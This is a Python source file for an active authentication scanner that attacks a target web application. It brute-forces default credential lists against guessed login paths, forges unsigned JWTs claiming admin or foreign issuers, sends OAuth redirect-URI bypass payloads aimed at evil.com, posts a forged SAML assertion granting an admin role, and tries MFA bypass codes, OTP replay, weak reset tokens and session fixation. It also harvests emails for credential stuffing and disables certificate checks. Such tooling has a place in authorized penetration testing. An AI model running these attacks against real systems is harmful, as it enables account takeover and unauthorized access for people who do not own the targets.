import requests, json, re, base64, hashlib, hmac, time
from urllib.parse import urljoin, urlparse, quote
from typing import Optional


class AuthSecurityScanner:
    def __init__(self, target_url: str, timeout: int = 15):
        self.target_url = target_url
        self.parsed = urlparse(target_url)
        self.domain = self.parsed.netloc
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        })

    def scan_jwt(self) -> list:
        findings = []

        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            text = resp.text + str(resp.headers)

            jwt_patterns = [
                r'eyJ[a-zA-Z0-9_-]+\.eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+',
                r'Bearer\s+eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+',
                r'token["\']\s*[:=]\s*["\']eyJ',
                r'access_token["\']\s*[:=]\s*["\']eyJ',
                r'jwt["\']\s*[:=]\s*["\']eyJ',
            ]

            cookies = {c.name: c.value for c in resp.cookies}
            for c_name, c_value in cookies.items():
                if c_value.startswith('eyJ'):
                    text += c_value

            found_tokens = []
            for pattern in jwt_patterns:
                matches = re.findall(pattern, text)
                for m in matches:
                    if 'Bearer' in m:
                        m = m.replace('Bearer ', '')
                    found_tokens.append(m)

            for token in set(found_tokens):
                parts = token.split('.')
                if len(parts) != 3:
                    continue

                try:
                    header_b64 = parts[0] + '=' * (4 - len(parts[0]) % 4)
                    header = json.loads(base64.urlsafe_b64decode(header_b64))
                except:
                    header = {}

                try:
                    payload_b64 = parts[1] + '=' * (4 - len(parts[1]) % 4)
                    payload = json.loads(base64.urlsafe_b64decode(payload_b64))
                except:
                    payload = {}

                token_findings = []

                if header.get('alg') == 'none':
                    token_findings.append({
                        'type': 'JWT Algorithm None',
                        'severity': 'Critical',
                        'evidence': f'JWT uses "none" algorithm - no signature verification',
                        'confidence': 'high',
                    })

                if header.get('alg', '').startswith('HS') and 'jku' in header:
                    token_findings.append({
                        'type': 'JWT JKU Injection Possible',
                        'severity': 'High',
                        'evidence': 'JWK Set URL specified in header - potential key injection',
                        'confidence': 'medium',
                    })

                if header.get('typ', '').lower() == 'jwt' and header.get('alg', '').lower() == 'none':
                    token_findings.append({
                        'type': 'JWT Type Confusion',
                        'severity': 'High',
                        'evidence': 'Token type and algorithm suggest type confusion attack',
                        'confidence': 'medium',
                    })

                if 'exp' in payload:
                    exp = payload['exp']
                    if exp > 9999999999:
                        exp = exp / 1000
                    if time.time() > exp:
                        token_findings.append({
                            'type': 'JWT Token Expired',
                            'severity': 'Info',
                            'evidence': f'Token expired at {exp}',
                            'confidence': 'info',
                        })
                    if exp - time.time() > 86400 * 365:
                        token_findings.append({
                            'type': 'JWT Excessive Expiration',
                            'severity': 'Medium',
                            'evidence': f'Token valid for >1 year',
                            'confidence': 'medium',
                        })

                if payload.get('admin') or payload.get('role') == 'admin':
                    token_findings.append({
                        'type': 'JWT Admin Privilege Claims',
                        'severity': 'High',
                        'evidence': 'Token contains admin/privileged claims',
                        'confidence': 'high',
                    })

                if token_findings:
                    token_findings[0]['token'] = token[:80] + '...'
                    token_findings[0]['header'] = header
                    token_findings[0]['payload'] = payload
                    findings.extend(token_findings)
                else:
                    findings.append({
                        'type': 'JWT Token Discovered',
                        'severity': 'Info',
                        'evidence': f'Header: {json.dumps(header)}, Payload: {json.dumps(payload)[:100]}',
                        'token': token[:80] + '...',
                        'confidence': 'info',
                    })

        except:
            pass

        return findings

    def scan_session_cookies(self) -> list:
        findings = []

        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            cookies = resp.cookies

            for cookie in cookies:
                cookie_issues = []
                c_name = cookie.name.lower()

                if not cookie.secure:
                    cookie_issues.append('Missing Secure flag')

                if not cookie.has_nonstandard_attr('HttpOnly'):
                    cookie_issues.append('Missing HttpOnly flag')

                same_site = ''
                set_cookie = resp.headers.get('Set-Cookie', '')
                if 'SameSite=' in set_cookie:
                    same_site_match = re.search(r'SameSite=(\w+)', set_cookie)
                    if same_site_match:
                        same_site = same_site_match.group(1)

                if not same_site or same_site.lower() == 'none':
                    if not cookie.secure:
                        cookie_issues.append('SameSite=None without Secure flag')

                if cookie.domain and cookie.domain.startswith('.'):
                    cookie_issues.append('Wildcard domain cookie')

                if not cookie.domain_specified:
                    cookie_issues.append('Domain not specified')

                if 'path' in str(cookie).lower() and '/' in str(cookie):
                    if cookie.path and cookie.path != '/':
                        cookie_issues.append('Restrictive path (not root)')
                    elif not cookie.path:
                        cookie_issues.append('Path not specified')

                if c_name in ['session', 'sessionid', 'sid', 'jsessionid', 'phpsessid',
                             'aspsessionid', 'cfid', 'cftoken', 'auth', 'token']:
                    if cookie_issues:
                        for issue in cookie_issues[:2]:
                            findings.append({
                                'type': f'Session Cookie Misconfiguration',
                                'severity': 'Medium',
                                'cookie_name': cookie.name,
                                'issue': issue,
                                'evidence': f'Cookie {cookie.name}: {issue}',
                                'confidence': 'high',
                            })

                    if cookie.has_nonstandard_attr('HttpOnly') and not cookie.secure:
                        findings.append({
                            'type': 'Session Cookie Without Secure Flag',
                            'severity': 'High',
                            'cookie_name': cookie.name,
                            'evidence': f'Session cookie {cookie.name} missing Secure flag',
                            'confidence': 'high',
                        })

            if 'SameSite' not in set_cookie and any(
                c.name.lower() in ['session', 'sessionid', 'auth', 'token', 'sid']
                for c in cookies
            ):
                findings.append({
                    'type': 'Missing SameSite Attribute',
                    'severity': 'Low',
                    'evidence': 'No SameSite attribute on session cookies - vulnerable to CSRF',
                    'confidence': 'medium',
                })

        except Exception:
            pass

        return findings

    def test_login_endpoints(self) -> list:
        findings = []

        login_paths = [
            '/login', '/signin', '/auth', '/api/auth/login', '/api/v1/auth',
            '/admin/login', '/user/login', '/account/login', '/authenticate',
            '/token', '/api/token', '/oauth/token', '/sign_in',
        ]

        common_creds = [
            {'username': 'admin', 'password': 'admin'},
            {'username': 'admin', 'password': 'password'},
            {'username': 'admin', 'password': 'admin123'},
            {'username': 'admin', 'password': '123456'},
            {'username': 'admin', 'password': 'password123'},
            {'username': 'root', 'password': 'root'},
            {'username': 'root', 'password': 'toor'},
            {'username': 'test', 'password': 'test'},
            {'username': 'user', 'password': 'user'},
            {'username': 'guest', 'password': 'guest'},
            {'username': 'administrator', 'password': 'administrator'},
            {'username': 'admin', 'password': 'letmein'},
            {'username': 'admin', 'password': 'welcome'},
            {'username': 'admin', 'password': 'Passw0rd!'},
            {'username': 'admin@admin.com', 'password': 'admin'},
            {'username': 'admin@example.com', 'password': 'admin'},
        ]

        for path in login_paths:
            try:
                url = urljoin(self.target_url, path)
                resp = self.session.get(url, timeout=self.timeout, verify=False)
                if resp.status_code == 200:
                    text = resp.text.lower()
                    if any(kw in text for kw in ['password', 'login', 'sign in', 'authenticate']):

                        for creds in common_creds:
                            try:
                                headers = {'Content-Type': 'application/json'}
                                r = self.session.post(url, json=creds, timeout=self.timeout,
                                                     verify=False, allow_redirects=False)
                                if r.status_code in [302, 200]:
                                    location = r.headers.get('Location', '')
                                    if 'error' not in r.text.lower()[:500]:
                                        findings.append({
                                            'type': 'Weak Credentials Accepted',
                                            'severity': 'Critical',
                                            'url': url,
                                            'credentials': creds,
                                            'evidence': f'Login successful with {creds["username"]}:{creds["password"]}',
                                            'confidence': 'high',
                                        })
                                        break
                            except:
                                continue

                        for method in ['POST']:
                            try:
                                resp1 = self.session.post(url, json={'username': 'existent_user', 'password': 'wrong'},
                                                         timeout=self.timeout, verify=False)
                                resp2 = self.session.post(url, json={'username': 'nonexistent_user_xyz_123', 'password': 'wrong'},
                                                         timeout=self.timeout, verify=False)
                                if resp1.text != resp2.text:
                                    findings.append({
                                        'type': 'User Enumeration Possible',
                                        'severity': 'Medium',
                                        'url': url,
                                        'evidence': 'Different responses for existent vs non-existent users',
                                        'confidence': 'high',
                                    })
                                    break
                            except:
                                continue

            except:
                continue
            break

        return findings

    def test_oauth(self) -> list:
        findings = []

        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            text = resp.text

            oauth_patterns = {
                'OAuth Client ID': r'(client_id|clientId)["\']?\s*[:=]\s*["\'][A-Za-z0-9._-]{20,}["\']',
                'OAuth Secret': r'(client_secret|clientSecret)["\']?\s*[:=]\s*["\'][A-Za-z0-9]{20,}["\']',
                'OAuth Redirect': r'(redirect_uri|redirectUri)["\']?\s*[:=]\s*["\'][^"\']+["\']',
                'OAuth Scope': r'(scope)["\']?\s*[:=]\s*["\'][^"\']+["\']',
            }

            for name, pattern in oauth_patterns.items():
                matches = re.findall(pattern, text, re.IGNORECASE)
                for match in matches:
                    findings.append({
                        'type': f'OAuth Misconfiguration - {name}',
                        'severity': 'High',
                        'evidence': f'{name} pattern found: {match[:80]}',
                        'confidence': 'medium',
                    })

            redirect_pattern = r'redirect[_-]?uri["\']?\s*[:=]\s*["\']([^"\']+)["\']'
            redirects = re.findall(redirect_pattern, text, re.IGNORECASE)
            for redirect in redirects:
                parsed = urlparse(redirect)
                if parsed.scheme == 'http':
                    findings.append({
                        'type': 'OAuth Redirect URI Over HTTP',
                        'severity': 'High',
                        'evidence': f'Redirect URI uses HTTP: {redirect}',
                        'confidence': 'high',
                    })
                if 'localhost' in parsed.netloc or '127.0.0.1' in parsed.netloc:
                    findings.append({
                        'type': 'OAuth Localhost Redirect URI',
                        'severity': 'High',
                        'evidence': f'Redirect URI points to localhost: {redirect}',
                        'confidence': 'high',
                    })

        except:
            pass

        return findings

    def test_cors(self) -> list:
        findings = []

        test_origins = [
            'https://evil.com',
            'https://attacker.com',
            'null',
            f'https://evil.{self.domain}',
            f'https://{self.domain}.evil.com',
            'https://evil.com/',
            'http://evil.com',
            'https://evil.com.eviler.com',
            'data:',
            'file://',
        ]

        for origin in test_origins:
            try:
                resp = self.session.get(
                    self.target_url,
                    headers={'Origin': origin},
                    timeout=self.timeout, verify=False
                )
                acao = resp.headers.get('Access-Control-Allow-Origin', '')
                acac = resp.headers.get('Access-Control-Allow-Credentials', '')
                acam = resp.headers.get('Access-Control-Allow-Methods', '')
                acah = resp.headers.get('Access-Control-Allow-Headers', '')

                if acao == '*':
                    if acac and acac.lower() == 'true':
                        findings.append({
                            'type': 'CORS Critical Misconfiguration',
                            'severity': 'Critical',
                            'evidence': f'Wildcard ACAO with Access-Control-Allow-Credentials: true',
                            'confidence': 'high',
                        })
                    else:
                        findings.append({
                            'type': 'CORS Wildcard Origin',
                            'severity': 'Medium',
                            'evidence': f'Access-Control-Allow-Origin: *',
                            'confidence': 'high',
                        })
                    break

                if origin in acao:
                    if acac and acac.lower() == 'true':
                        findings.append({
                            'type': 'CORS Reflective Origin with Credentials',
                            'severity': 'High',
                            'evidence': f'Reflecting origin "{origin}" with credentials',
                            'confidence': 'high',
                        })
                        break

                if origin == 'null' and 'null' in acao:
                    findings.append({
                        'type': 'CORS Null Origin Accepted',
                        'severity': 'High',
                        'evidence': '"null" origin reflected in ACAO (sandboxed iframes can bypass)',
                        'confidence': 'high',
                    })
                    break

            except:
                continue

        try:
            resp = self.session.options(
                self.target_url,
                headers={'Origin': 'https://evil.com'},
                timeout=self.timeout, verify=False
            )
            acam = resp.headers.get('Access-Control-Allow-Methods', '')
            if acam and '*' in acam:
                findings.append({
                    'type': 'CORS Preflight Allows All Methods',
                    'severity': 'Medium',
                    'evidence': f'Access-Control-Allow-Methods: {acam}',
                    'confidence': 'medium',
                })
        except:
            pass

        return findings

    def test_brute_force_protection(self) -> list:
        findings = []

        try:
            login_url = urljoin(self.target_url, '/api/login')
            resp = self.session.get(login_url, timeout=self.timeout, verify=False)
            if resp.status_code not in [200, 401, 403]:
                login_url = urljoin(self.target_url, '/login')

            responses = []
            for i in range(15):
                try:
                    r = self.session.post(
                        login_url,
                        json={'username': f'user{i}', 'password': 'wrongpassword'},
                        timeout=3, verify=False
                    )
                    responses.append({
                        'status': r.status_code,
                        'content_length': len(r.text),
                        'headers': dict(r.headers),
                    })
                except:
                    responses.append({'status': 0})

            time_sensitive = any('Retry-After' in r.get('headers', {}) for r in responses)
            status_blocked = any(r['status'] == 429 for r in responses)
            content_blocked = any('blocked' in str(r).lower() or 'too many' in str(r).lower()
                                  for r in responses)

            if not any([time_sensitive, status_blocked, content_blocked]):
                if len(responses) >= 10:
                    findings.append({
                        'type': 'Missing Brute Force Protection',
                        'severity': 'High',
                        'evidence': f'{len(responses)} rapid login attempts without blocking',
                        'confidence': 'high',
                    })

        except:
            pass

        return findings

    def _check_oauth2_flow_discovery(self) -> list:
        findings = []
        for ep in ['/oauth/authorize', '/oauth/token', '/oauth/revoke']:
            try:
                url = urljoin(self.target_url, ep)
                resp = self.session.get(url, timeout=self.timeout, verify=False)
                if resp.status_code in [200, 302, 401, 400]:
                    findings.append({
                        'type': 'OAuth2 Endpoint Discovered',
                        'severity': 'Info',
                        'url': url,
                        'evidence': f'OAuth2 endpoint accessible: {url} (HTTP {resp.status_code})',
                        'confidence': 'info',
                    })
            except:
                pass
        try:
            wk_url = urljoin(self.target_url, '/.well-known/oauth-authorization-server')
            resp = self.session.get(wk_url, timeout=self.timeout, verify=False)
            if resp.status_code == 200:
                try:
                    wk_data = resp.json()
                    relevant = ['issuer', 'authorization_endpoint', 'token_endpoint',
                                'jwks_uri', 'response_types_supported']
                    found = [f for f in relevant if f in wk_data]
                    if found:
                        findings.append({
                            'type': 'Well-Known OAuth Authorization Server',
                            'severity': 'Info',
                            'url': wk_url,
                            'evidence': f'OAuth2 AS metadata found. Fields: {", ".join(found)}',
                            'confidence': 'info',
                        })
                except:
                    pass
        except:
            pass
        return findings

    def _check_oidc_token_injection(self) -> list:
        findings = []

        def _forge_jwt(sub_claim):
            header = base64.urlsafe_b64encode(
                json.dumps({'alg': 'HS256', 'typ': 'JWT'}).encode()
            ).rstrip(b'=').decode()
            payload = base64.urlsafe_b64encode(
                json.dumps({'sub': sub_claim}).encode()
            ).rstrip(b'=').decode()
            sig = base64.urlsafe_b64encode(b'x').rstrip(b'=').decode()
            return f'{header}.{payload}.{sig}'

        for ep in ['/userinfo', '/me']:
            try:
                url = urljoin(self.target_url, ep)
                resp = self.session.get(url, timeout=self.timeout, verify=False)
                if resp.status_code in [200, 401, 403]:
                    forged = _forge_jwt('admin')
                    r = self.session.get(
                        url,
                        headers={'Authorization': f'Bearer {forged}'},
                        timeout=self.timeout, verify=False
                    )
                    if r.status_code == 200 and len(r.text) > 0:
                        findings.append({
                            'type': 'OIDC Token Injection',
                            'severity': 'Critical',
                            'url': url,
                            'evidence': 'Server accepted forged JWT with manipulated sub claim',
                            'confidence': 'high',
                        })
            except:
                pass
        return findings

    def _check_openid_connect_confusion(self) -> list:
        findings = []
        tokens = []
        for issuer in ['https://evil.com', 'https://attacker.com', 'https://malicious.auth.com']:
            try:
                h = base64.urlsafe_b64encode(json.dumps({'alg': 'HS256', 'typ': 'JWT'}).encode()).rstrip(b'=').decode()
                p = base64.urlsafe_b64encode(json.dumps({'sub': 'test', 'iss': issuer}).encode()).rstrip(b'=').decode()
                s = base64.urlsafe_b64encode(b'x').rstrip(b'=').decode()
                tokens.append((issuer, f'{h}.{p}.{s}'))
            except:
                continue
        for ep in ['/userinfo', '/me', '/api/user', '/api/me']:
            url = urljoin(self.target_url, ep)
            try:
                resp = self.session.get(url, timeout=self.timeout, verify=False)
                if resp.status_code == 401:
                    for issuer, token in tokens:
                        try:
                            r = self.session.get(
                                url, headers={'Authorization': f'Bearer {token}'},
                                timeout=self.timeout, verify=False
                            )
                            if r.status_code == 200:
                                findings.append({
                                    'type': 'OpenID Connect Confusion',
                                    'severity': 'High',
                                    'url': url,
                                    'evidence': f'Server accepted token from foreign issuer {issuer}',
                                    'confidence': 'high',
                                })
                        except:
                            continue
            except:
                continue
        return findings

    def _add_finding(self, findings: list, ftype: str, severity: str, evidence: str, confidence: str = 'high', **extra):
        finding = {
            'type': ftype,
            'severity': severity,
            'evidence': evidence,
            'confidence': confidence,
        }
        finding.update(extra)
        findings.append(finding)

    def _check_oauth_redirect_uri_bypass(self) -> list:
        findings = []
        endpoints = ['/oauth/authorize', '/oauth2/authorize', '/auth/oauth2', '/connect/authorize']
        payloads = [
            'redirect_uri=https://evil.com',
            'redirect_uri=https://target.com.evil.com',
            'redirect_uri=https://target.com@evil.com',
            'redirect_uri=https://target.com//evil.com',
            'redirect_uri=https://evil.com/#target.com',
            'redirect_uri=https://evil.com\\@target.com',
        ]
        for ep in endpoints:
            for payload in payloads:
                try:
                    sep = '?' if '?' not in ep and '?' not in payload else '&'
                    url = urljoin(self.target_url, f'{ep}{sep}{payload}')
                    resp = self.session.get(url, timeout=self.timeout, verify=False, allow_redirects=False)
                    loc = resp.headers.get('Location', '')
                    if 'evil.com' in loc or 'evil.com' in resp.text:
                        self._add_finding(findings, 'OAuth Redirect URI Bypass', 'Critical',
                            f'Redirect URI bypass on {ep} with {payload} - redirects to evil.com',
                            url=url, payload=payload)
                        break
                except:
                    continue
        return findings

    def _check_saml_xml_signature_wrapping(self) -> list:
        findings = []
        endpoints = ['/saml/acs', '/Shibboleth.sso/SAML2/POST', '/adfs/ls', '/auth/saml']
        payload = '''<?xml version="1.0" encoding="UTF-8"?>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
                xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"
                Destination="{ep}" ID="response123">
  <saml:Assertion ID="valid" IssueInstant="2025-01-01T00:00:00Z">
    <saml:Conditions NotBefore="2020-01-01T00:00:00Z" NotOnOrAfter="2030-01-01T00:00:00Z"/>
    <saml:AttributeStatement>
      <saml:Attribute Name="role"><saml:AttributeValue>admin</saml:AttributeValue></saml:Attribute>
    </saml:AttributeStatement>
  </saml:Assertion>
  <saml:Assertion ID="original" IssueInstant="2025-01-01T00:00:00Z">
    <saml:Conditions NotBefore="2020-01-01T00:00:00Z" NotOnOrAfter="2030-01-01T00:00:00Z"/>
    <saml:AttributeStatement>
      <saml:Attribute Name="role"><saml:AttributeValue>user</saml:AttributeValue></saml:Attribute>
    </saml:AttributeStatement>
  </saml:Assertion>
</samlp:Response>'''
        for ep in endpoints:
            try:
                url = urljoin(self.target_url, ep)
                xml_payload = payload.replace('{ep}', ep)
                resp = self.session.post(url, data={'SAMLResponse': base64.b64encode(xml_payload.encode()).decode()},
                                        timeout=self.timeout, verify=False)
                if resp.status_code == 200 and 'admin' in resp.text.lower()[:2000]:
                    self._add_finding(findings, 'SAML XML Signature Wrapping', 'Critical',
                        f'SAML signature wrapping possible on {ep} - duplicate Assertion with admin role accepted',
                        url=url)
            except:
                continue
        return findings

    def _check_session_entropy(self) -> list:
        findings = []
        session_ids = []
        for _ in range(5):
            try:
                resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
                for c in resp.cookies:
                    if c.name.lower() in ['phpsessid', 'jsessionid', 'asp.net_sessionid',
                                          'aspsessionid', 'cfid', 'cftoken', 'sessionid', 'sid']:
                        session_ids.append(c.value)
            except:
                continue
        if len(session_ids) >= 3:
            unique = len(set(session_ids))
            if unique <= 1:
                self._add_finding(findings, 'Weak Session Entropy', 'High',
                    f'Session ID never changes across {len(session_ids)} requests - possible fixation',
                    session_ids=session_ids)
                return findings
            numeric = all(v.isdigit() for v in session_ids)
            hex_vals = []
            try:
                hex_vals = [int(v, 16) for v in session_ids if re.match(r'^[0-9a-f]+$', v, re.I)]
            except:
                pass
            if numeric:
                diffs = [int(session_ids[i+1]) - int(session_ids[i]) for i in range(len(session_ids)-1)]
                if all(d == 1 for d in diffs):
                    self._add_finding(findings, 'Weak Session Entropy', 'High',
                        f'Session IDs are sequential numeric - fully predictable',
                        session_ids=session_ids)
            elif len(hex_vals) == len(session_ids):
                diffs = [hex_vals[i+1] - hex_vals[i] for i in range(len(hex_vals)-1)]
                if len(set(diffs)) <= 2:
                    self._add_finding(findings, 'Weak Session Entropy', 'High',
                        f'Session IDs appear to be sequential hex - likely predictable',
                        session_ids=session_ids)
            try:
                ts_patterns = [base64.b64decode(v).decode(errors='ignore') for v in session_ids]
                if any(re.search(r'\d{4}-\d{2}-\d{2}', t) for t in ts_patterns):
                    self._add_finding(findings, 'Weak Session Entropy', 'High',
                        f'Session ID contains timestamp - potentially predictable',
                        session_ids=session_ids)
            except:
                pass
        return findings

    def _check_password_reset_flaws(self) -> list:
        findings = []
        reset_endpoints = ['/forgot-password', '/reset-password', '/api/auth/reset',
                          '/password-reset', '/forgot']
        for ep in reset_endpoints:
            try:
                url = urljoin(self.target_url, ep)
                resp = self.session.get(url, timeout=self.timeout, verify=False)
                if resp.status_code == 200:
                    text = resp.text.lower()
                    if any(kw in text for kw in ['reset', 'forgot', 'recover']):
                        self._add_finding(findings, 'Password Reset Endpoint Discovered', 'Info',
                            f'Password reset endpoint found: {url}', url=url, confidence='info')
                        try:
                            r1 = self.session.post(url,
                                json={'email': 'existing@user.com'}, timeout=self.timeout, verify=False)
                            r2 = self.session.post(url,
                                json={'email': 'nonexistent_xyzabc123@test.com'}, timeout=self.timeout, verify=False)
                            if r1.text != r2.text or r1.status_code != r2.status_code:
                                self._add_finding(findings, 'Account Enumeration via Password Reset', 'Medium',
                                    f'Password reset reveals account existence at {url}',
                                    url=url)
                            if 'token=' in r1.text or 'code=' in r1.text or 'reset=' in r1.text:
                                self._add_finding(findings, 'Reset Token in Response', 'High',
                                    f'Password reset token visible in response body at {url}',
                                    url=url)
                        except:
                            pass
                        try:
                            for weak in ['123456', '123457']:
                                r = self.session.post(url,
                                    json={'email': 'test@test.com', 'token': weak, 'password': 'NewPass1!'},
                                    timeout=self.timeout, verify=False)
                                if r.status_code in [200, 302]:
                                    self._add_finding(findings, 'Weak Password Reset Token', 'High',
                                        f'Weak reset token "{weak}" was accepted at {url}',
                                        url=url, token=weak)
                                    break
                        except:
                            pass
            except:
                continue
        return findings

    def _check_mfa_bypass(self) -> list:
        findings = []
        mfa_endpoints = ['/mfa', '/2fa', '/verify-otp', '/api/auth/mfa', '/totp']
        bypass_payloads = [
            {'otp': ''}, {'code': None}, {'otp': '000000'}, {'code': '123456'},
            {'otp': '111111'}, {'code': '999999'},
        ]
        for ep in mfa_endpoints:
            try:
                url = urljoin(self.target_url, ep)
                resp = self.session.get(url, timeout=self.timeout, verify=False)
                if resp.status_code == 200:
                    self._add_finding(findings, 'MFA Endpoint Discovered', 'Info',
                        f'MFA endpoint found: {url}', url=url, confidence='info')
                    for payload in bypass_payloads:
                        try:
                            r = self.session.post(url, json=payload, timeout=self.timeout, verify=False)
                            if r.status_code in [200, 302]:
                                loc = r.headers.get('Location', '')
                                if 'error' not in r.text[:300].lower() and 'invalid' not in r.text[:300].lower():
                                    self._add_finding(findings, 'MFA Bypass', 'Critical',
                                        f'MFA bypassed on {url} with payload {json.dumps(payload)}',
                                        url=url, payload=payload)
                                    break
                        except:
                            continue
                    try:
                        r1 = self.session.post(url, json={'code': '555555'}, timeout=self.timeout, verify=False)
                        r2 = self.session.post(url, json={'code': '555555'}, timeout=self.timeout, verify=False)
                        if r2.status_code in [200, 302] and r1.status_code in [200, 302]:
                            self._add_finding(findings, 'MFA OTP Replay', 'Critical',
                                f'Same OTP accepted twice on {url} - OTP replay possible',
                                url=url)
                    except:
                        pass
            except:
                continue
        try:
            protected = urljoin(self.target_url, '/dashboard')
            r = self.session.get(protected, timeout=self.timeout, verify=False)
            if r.status_code == 200 and any(kw in r.text.lower() for kw in ['dashboard', 'profile', 'account']):
                self._add_finding(findings, 'MFA Not Enforced', 'Critical',
                    f'Protected resource accessible without MFA at {protected}',
                    url=protected)
        except:
            pass
        return findings

    def _check_default_credentials(self) -> list:
        findings = []
        creds_list = [
            ('admin', 'admin'), ('admin', 'password'), ('admin', '123456'), ('admin', 'changeme'),
            ('root', 'root'), ('test', 'test'), ('guest', 'guest'), ('user', 'user'),
            ('administrator', 'administrator'), ('admin', 'admin123'),
            ('admin', 'Passw0rd'), ('admin', 'letmein'), ('admin', 'welcome'), ('admin', 'Pass1234'),
            ('admin', 'test123'), ('webmaster', 'webmaster'), ('backup', 'backup'),
            ('support', 'support'), ('tomcat', 'tomcat'), ('jboss', 'jboss'),
            ('oracle', 'oracle'), ('postgres', 'postgres'),
            ('admin', 'p@ssw0rd'), ('admin', 'secret'), ('admin', 'password123'), ('admin', 'root'),
            ('admin', '12345678'), ('admin', 'abc123'), ('admin', 'qwerty'), ('admin', 'cisco'),
        ]
        login_paths = ['/login', '/admin', '/api/login', '/auth', '/signin']
        for path in login_paths:
            url = urljoin(self.target_url, path)
            for username, password in creds_list:
                try:
                    r = self.session.post(url, json={'username': username, 'password': password},
                                         timeout=self.timeout, verify=False, allow_redirects=False)
                    if r.status_code in [302, 301]:
                        loc = r.headers.get('Location', '')
                        if 'error' not in loc.lower() and 'login' not in loc.lower():
                            self._add_finding(findings, 'Default Credentials Accepted', 'Critical',
                                f'Default credentials {username}:{password} work on {url}',
                                url=url, credentials={'username': username, 'password': password})
                            break
                    elif r.status_code == 200:
                        text_lower = r.text.lower()
                        if any(kw in text_lower[:1000] for kw in ['welcome', 'dashboard', 'logout', 'profile']):
                            self._add_finding(findings, 'Default Credentials Accepted', 'Critical',
                                f'Default credentials {username}:{password} work on {url}',
                                url=url, credentials={'username': username, 'password': password})
                            break
                except:
                    continue
        return findings

    def _check_account_enumeration(self) -> list:
        findings = []
        endpoints = ['/signup', '/register']
        for ep in endpoints:
            try:
                url = urljoin(self.target_url, ep)
                resp = self.session.get(url, timeout=self.timeout, verify=False)
                if resp.status_code == 200:
                    self._add_finding(findings, 'Registration Endpoint Found', 'Info',
                        f'Registration endpoint: {url}', url=url, confidence='info')
            except:
                continue
        login_url = urljoin(self.target_url, '/login')
        try:
            resp_valid = self.session.post(login_url, json={'username': 'admin', 'password': 'wrong_wrong'},
                                          timeout=self.timeout, verify=False)
            resp_invalid = self.session.post(login_url, json={'username': 'nonexistent_user_abc_xyz_999', 'password': 'wrong_wrong'},
                                            timeout=self.timeout, verify=False)
            if resp_valid.text != resp_invalid.text or resp_valid.status_code != resp_invalid.status_code:
                self._add_finding(findings, 'Account Enumeration via Login', 'Medium',
                    f'Login responses differ for valid vs invalid usernames at {login_url}',
                    url=login_url)
            diff = abs(len(resp_valid.text) - len(resp_invalid.text))
            if diff > 0:
                self._add_finding(findings, 'Account Enumeration via Response Length', 'Medium',
                    f'Response length differs by {diff} bytes for valid vs invalid usernames at {login_url}',
                    url=login_url)
        except:
            pass
        return findings

    def _check_credential_stuffing_hibp(self) -> list:
        findings = []
        emails = set()
        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            emails.update(re.findall(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}', resp.text))
        except:
            pass
        weak_passwords = ['password', '123456', 'qwerty']
        login_url = urljoin(self.target_url, '/login')
        for pw in weak_passwords:
            try:
                r = self.session.post(login_url, json={'username': 'test_new_user', 'password': pw},
                                     timeout=self.timeout, verify=False)
                if r.status_code in [200, 302]:
                    self._add_finding(findings, 'Weak Password Accepted', 'Medium',
                        f'Weak password "{pw}" accepted at {login_url}',
                        url=login_url, password=pw)
            except:
                continue
        if emails:
            self._add_finding(findings, 'Emails Discovered for Credential Stuffing', 'Info',
                f'{len(emails)} email addresses found in page content - may be targeted for credential stuffing',
                emails=list(emails)[:5], confidence='info')
        return findings

    def _check_session_fixation_deep(self) -> list:
        findings = []
        session_cookies = ['PHPSESSID', 'JSESSIONID', 'ASPSESSIONID', 'ASP.NET_SessionId', 'CFID', 'CFTOKEN']
        for sc in session_cookies:
            try:
                fix_value = f'KNOWN_FIXATION_VALUE_{sc}_12345'
                resp = self.session.get(self.target_url, timeout=self.timeout, verify=False,
                                       cookies={sc: fix_value})
                for c in resp.cookies:
                    if c.name.upper() == sc.upper() or c.name.upper().replace('-', '_') == sc.upper().replace('-', '_'):
                        if c.value == fix_value:
                            self._add_finding(findings, 'Session Fixation', 'High',
                                f'Session cookie {sc} retains pre-set value {fix_value} - fixation possible',
                                cookie_name=sc)
                            break
            except:
                continue
        return findings

    def full_auth_scan(self) -> list:
        all_findings = []
        all_findings.extend(self.scan_jwt())
        all_findings.extend(self.scan_session_cookies())
        all_findings.extend(self.test_login_endpoints())
        all_findings.extend(self.test_oauth())
        all_findings.extend(self.test_cors())
        all_findings.extend(self.test_brute_force_protection())
        all_findings.extend(self._check_oauth2_flow_discovery())
        all_findings.extend(self._check_oidc_token_injection())
        all_findings.extend(self._check_openid_connect_confusion())
        all_findings.extend(self._check_oauth_redirect_uri_bypass())
        all_findings.extend(self._check_saml_xml_signature_wrapping())
        all_findings.extend(self._check_session_entropy())
        all_findings.extend(self._check_password_reset_flaws())
        all_findings.extend(self._check_mfa_bypass())
        all_findings.extend(self._check_default_credentials())
        all_findings.extend(self._check_account_enumeration())
        all_findings.extend(self._check_credential_stuffing_hibp())
        all_findings.extend(self._check_session_fixation_deep())
        return all_findings
